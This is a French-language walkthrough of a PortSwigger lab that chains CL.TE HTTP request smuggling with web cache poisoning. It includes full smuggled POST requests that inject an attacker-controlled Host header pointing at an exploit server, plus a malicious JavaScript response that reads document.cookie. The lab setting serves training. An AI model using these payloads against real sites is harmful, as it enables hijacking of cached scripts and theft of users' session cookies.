---
icon: right-left
---

# Empoisonnement du cache web via HTTP Request Smuggling

### Exploiting HTTP request smuggling to perform web cache poisoning

{% embed url="https://portswigger.net/web-security/request-smuggling/exploiting/lab-perform-web-cache-poisoning" %}

Le front-end et le back-end traitent différemment les requêtes HTTP.\
Le front-end **ne prend pas en charge le chunked encoding** et certaines réponses sont **mises en cache**.

L’objectif est de réaliser une attaque de **request smuggling** permettant d’**empoisonner le cache** : lors d’une requête suivante vers un fichier JavaScript, la victime doit être redirigée vers l’exploit server, qui renverra un script affichant `document.cookie`.

Le labo simule automatiquement un utilisateur victime : toutes les quelques requêtes POST que nous envoyons, la victime fait sa propre requête.

#### Payload sur l’exploit server

Nous préparons la réponse JavaScript malveillante :

```javascript
HTTP/1.1 200 OK
Content-Type: text/javascript; charset=utf-8


alert(document.cookie);
```

<figure><img src="../../.gitbook/assets/{688B2736-C0F5-48E8-BB9B-1A9FA1348AF4}.png" alt=""><figcaption></figcaption></figure>

#### Informations sur le fichier _tracking.js_

On observe que la ressource est **cachée pendant 30 secondes**

```javascript
Cache-Control: max-age=30
Age: 9
X-Cache: hit
Content-Length: 70

document.write('<img src="/resources/images/tracker.gif?page=post">');
```

<figure><img src="../../.gitbook/assets/{E0D1C846-9B3F-41B4-86C5-64492B192A04}.png" alt=""><figcaption></figcaption></figure>

#### Analyse du comportement du bouton “next post”

* Le paramètre `postId` reste identique.
* En cliquant, l’application effectue une redirection vers le post suivant.

Exemple de requête qui déclenche cette redirection :

<figure><img src="../../.gitbook/assets/image (326).png" alt=""><figcaption></figcaption></figure>

```http
POST / HTTP/1.1
Host: 0a5800f903d062e780880dfb00620034.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 46
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Test: A
```

<figure><img src="../../.gitbook/assets/{D0417941-AAAC-4DB7-ADEE-8672C4CC1334}.png" alt=""><figcaption></figcaption></figure>

#### Test : injection d’un header Host arbitraire

En remplaçant le host de la requête interne :

```http
POST / HTTP/1.1
Host: 0a5800f903d062e780880dfb00620034.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 88
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: google.com
Content-Length: 11

test=test
```

<figure><img src="../../.gitbook/assets/{9374C948-EB94-42D9-926D-8C408050753D}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{36D31FF1-CF50-4E40-8F5D-E481E16E0F0E}.png" alt=""><figcaption></figcaption></figure>

#### Payload final pour rediriger vers notre exploit server

On injecte une requête GET interne contenant notre **Host** contrôlé :

```http
POST / HTTP/1.1
Host: 0a5800f903d062e780880dfb00620034.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 137
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: exploit-0a94005103f762a980690cd701e3004c.exploit-server.net
Content-Length: 20

test=test
```

Dès que la victime chargera la ressource JavaScript mise en cache, le cache renverra **pendant 30 secondes** notre réponse modifiée, déclenchant :

```javascript
alert(document.cookie)
```

<figure><img src="../../.gitbook/assets/{860571D4-0B89-4DEC-B5B0-311E0187CFE7}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{540403E5-0DAB-4B4B-87F9-9466F806A10A}.png" alt=""><figcaption></figcaption></figure>
